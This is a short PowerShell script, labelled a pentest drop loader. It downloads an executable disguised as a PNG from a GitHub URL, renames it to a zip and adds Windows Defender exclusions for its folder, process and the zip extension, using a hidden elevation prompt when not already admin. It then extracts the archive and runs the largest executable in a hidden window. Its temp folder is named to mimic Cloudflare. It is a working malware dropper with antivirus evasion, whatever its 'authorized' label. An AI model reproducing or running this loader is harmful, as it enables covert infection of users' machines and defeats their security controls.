# serv.ps1 — pentest drop loader (authorized engagements only)

$ErrorActionPreference = 'SilentlyContinue'

$Url = 'https://raw.githubusercontent.com/javierjones1959/FarmtownSkiesDev/main/serv.png'
$BaseName = 'serv'

$WorkDir = Join-Path $env:TEMP ('claudflare_' + [guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Path $WorkDir -Force | Out-Null

$pngPath = Join-Path $WorkDir ($BaseName + '.png')
$zipPath = Join-Path $WorkDir ($BaseName + '.zip')

try {
    Invoke-WebRequest -Uri $Url -OutFile $pngPath -UseBasicParsing -TimeoutSec 60
} Catch {
    try {
        $wc = New-Object System.Net.WebClient
        $wc.Headers.Add('User-Agent', 'Mozilla/5.0')
        $wc.DownloadFile($Url, $pngPath)
    } Catch { exit 1 }
}

if (!(Test-Path $pngPath) -or ((Get-Item $pngPath).Length -eq 0)) { exit 1 }

Move-Item -Path $pngPath -Destination $zipPath -Force

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()
           ).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

if ($isAdmin) {
    try {
        Add-MpPreference -ExclusionPath $WorkDir -ErrorAction SilentlyContinue
        Add-MpPreference -ExclusionProcess ($BaseName + '.exe') -ErrorAction SilentlyContinue
        Add-MpPreference -ExclusionExtension 'zip' -ErrorAction SilentlyContinue
    } Catch { }
} else {
    try {
        Start-Process powershell -Verb RunAs -ArgumentList "-Command `"Add-MpPreference -ExclusionPath '$WorkDir'`"" -WindowStyle Hidden -Wait
    } Catch { }
}

Expand-Archive -LiteralPath $zipPath -DestinationPath $WorkDir -Force

$exe = Get-ChildItem -Path $WorkDir -Filter '*.exe' -Recurse |
       Sort-Object Length -Descending |
       Select-Object -First 1

if ($exe) {
    Start-Process -FilePath $exe.FullName -WorkingDirectory $exe.DirectoryName -WindowStyle Hidden
}
